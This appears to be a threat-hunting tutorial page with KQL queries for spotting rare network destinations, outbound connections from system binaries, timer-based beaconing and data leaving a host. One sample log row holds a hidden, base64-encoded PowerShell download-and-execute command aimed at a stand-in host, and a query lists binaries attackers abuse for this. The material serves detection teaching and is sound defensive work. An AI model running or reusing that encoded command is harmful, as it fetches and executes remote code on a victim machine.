---
title: Hunting network activity and beacons
group: Threat hunting
summary: Queries for rare destinations, processes that shouldn't talk to the internet, connections right after a suspicious process starts, regular beaconing found from the gaps between connections, and data leaving a host.
---
Malware has to talk to its operator. Network logs (`DeviceNetworkEvents` here; firewall logs such as `CommonSecurityLog` in Sentinel) show which process connected where, and that's often the most reliable way to spot an infection that hides everything else.

## Rare destinations

Most devices talk to the same handful of services. A destination that **only one device** ever contacts is worth a look:

```kql
DeviceNetworkEvents
| summarize Devices = dcount(DeviceName), Connections = count(), Processes = make_set(InitiatingProcessFileName) by RemoteUrl, RemoteIP
| where Devices == 1
| sort by Connections desc
```

```text
RemoteUrl              | RemoteIP      | Devices | Connections | Processes
-----------------------+---------------+---------+-------------+-------------------------------------------------
cdn-update.example.net | 198.51.100.77 |       1 |         514 | ["rundll32.exe","powershell.exe","certutil.exe"]
(1 row)
```

"Rare" depends on the size of your estate. In a large company, use a threshold like "fewer than 3 devices" and compare against a longer baseline (the previous 30 days, say) with a `leftanti` join.

## Processes that shouldn't talk

Browsers, Office and Teams talk to the internet all day. `rundll32.exe`, `certutil.exe`, `regsvr32.exe` and `powershell.exe` making outbound connections is far less common, and in many companies it's never legitimate:

```kql
DeviceNetworkEvents
| where InitiatingProcessFileName in~ ("rundll32.exe", "regsvr32.exe", "certutil.exe", "mshta.exe", "powershell.exe", "bitsadmin.exe")
| summarize Connections = count(), First = min(Timestamp), Last = max(Timestamp) by DeviceName, InitiatingProcessFileName, RemoteIP, RemoteUrl
| sort by First asc
```

```text
DeviceName             | InitiatingProcessFileName | RemoteIP      | RemoteUrl              | Connections | First                | Last
-----------------------+---------------------------+---------------+------------------------+-------------+----------------------+---------------------
ws-07.corp.example.org | powershell.exe            | 198.51.100.77 | cdn-update.example.net |           1 | 2026-12-10T14:21:28Z | 2026-12-10T14:21:28Z
ws-07.corp.example.org | certutil.exe              | 198.51.100.77 | cdn-update.example.net |           1 | 2026-12-10T14:21:48Z | 2026-12-10T14:21:48Z
ws-07.corp.example.org | rundll32.exe              | 198.51.100.77 | cdn-update.example.net |         512 | 2026-12-10T14:22:17Z | 2026-12-12T08:58:46Z
(3 rows)
```

## Beaconing: connections on a timer (T1071)

A beacon checks in at a fixed interval, usually with a little random **jitter** so the gaps aren't identical. People and browsers don't behave like that. Measure the gaps between one process's connections to one destination, then look for many connections with gaps that barely vary:

```kql
DeviceNetworkEvents
| sort by DeviceName asc, InitiatingProcessFileName asc, RemoteIP asc, Timestamp asc
| extend SameFlow = DeviceName == prev(DeviceName) and InitiatingProcessFileName == prev(InitiatingProcessFileName) and RemoteIP == prev(RemoteIP)
| extend GapSec = iff(SameFlow, (Timestamp - prev(Timestamp)) / 1s, real(null))
| where isnotnull(GapSec)
| summarize Connections = count(), AvgGap = avg(GapSec), StDev = stdev(GapSec) by DeviceName, InitiatingProcessFileName, RemoteIP
| where Connections >= 20
| extend Jitter = round(StDev / AvgGap, 2)
| where Jitter < 0.2
| project DeviceName, InitiatingProcessFileName, RemoteIP, Connections, AvgGapMin = round(AvgGap / 60, 1), Jitter
```

```text
DeviceName             | InitiatingProcessFileName | RemoteIP      | Connections | AvgGapMin | Jitter
-----------------------+---------------------------+---------------+-------------+-----------+-------
ws-07.corp.example.org | rundll32.exe              | 198.51.100.77 |         511 |         5 |   0.06
(1 row)
```

`Jitter` is the standard deviation divided by the average (the coefficient of variation). Below about 0.2 means "regular"; ordinary browsing is usually well above 1.

Things that beacon legitimately (update checkers, telemetry, monitoring agents) will show up too. Each one you confirm goes into an allow list.

## What started right before the connection

Join the first connection to a new destination with process starts on the same device shortly before it, to find the program responsible:

```kql
let FirstContact = DeviceNetworkEvents
    | where RemoteIP == "198.51.100.77"
    | summarize FirstSeen = min(Timestamp) by DeviceName;
FirstContact
| join kind=inner (DeviceProcessEvents | project DeviceName, Timestamp, FileName, ProcessCommandLine) on DeviceName
| where Timestamp between (FirstSeen - 2m .. FirstSeen)
| project Timestamp, DeviceName, FileName, ProcessCommandLine
| sort by Timestamp asc
```

```text
Timestamp            | DeviceName             | FileName       | ProcessCommandLine
---------------------+------------------------+----------------+------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------
2026-12-10T14:21:07Z | ws-07.corp.example.org | WINWORD.EXE    | "WINWORD.EXE" /n "C:\Users\hana\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\Q4KX2\Invoice_Dec2026.docm"
2026-12-10T14:21:26Z | ws-07.corp.example.org | powershell.exe | powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBjAGQAbgAtAHUAcABkAGEAdABlAC4AZQB4AGEAbQBwAGwAZQAuAG4AZQB0AC8AYQAnACkA
(2 rows)
```

## Is anyone else talking to it?

Once you have one bad address, the next question is always "who else?":

```kql
let bad = dynamic(["198.51.100.77"]);
let badHost = dynamic(["cdn-update.example.net"]);
DeviceNetworkEvents
| where RemoteIP in (bad) or RemoteUrl in~ (badHost)
| summarize Connections = count(), First = min(Timestamp), Last = max(Timestamp) by DeviceName
```

```text
DeviceName             | Connections | First                | Last
-----------------------+-------------+----------------------+---------------------
ws-07.corp.example.org |         514 | 2026-12-10T14:21:28Z | 2026-12-12T08:58:46Z
(1 row)
```

In Sentinel you'd also search sign-in, firewall, proxy and DNS tables, and the `ThreatIntelIndicators` table, for the same address.

## Data leaving

Large uploads to an unusual destination (T1048) show up as bytes sent. Defender's `DeviceNetworkEvents` doesn't record byte counts (and neither does the sample table), but firewall and proxy logs do, such as the `SentBytes` column of `CommonSecurityLog` in Sentinel. The pattern is: `summarize Sent = sum(SentBytes) by DeviceName, RemoteIP, bin(Timestamp, 1h)` and compare each device with its own normal using `make-series` and `series_decompose_anomalies` (see [time series](/kql-reference/time-series-and-anomalies)).

The [K4](/tracks/kql-hunting/k04-from-phishing-to-beacon) lesson of the track follows one beacon from the phishing email that started it.
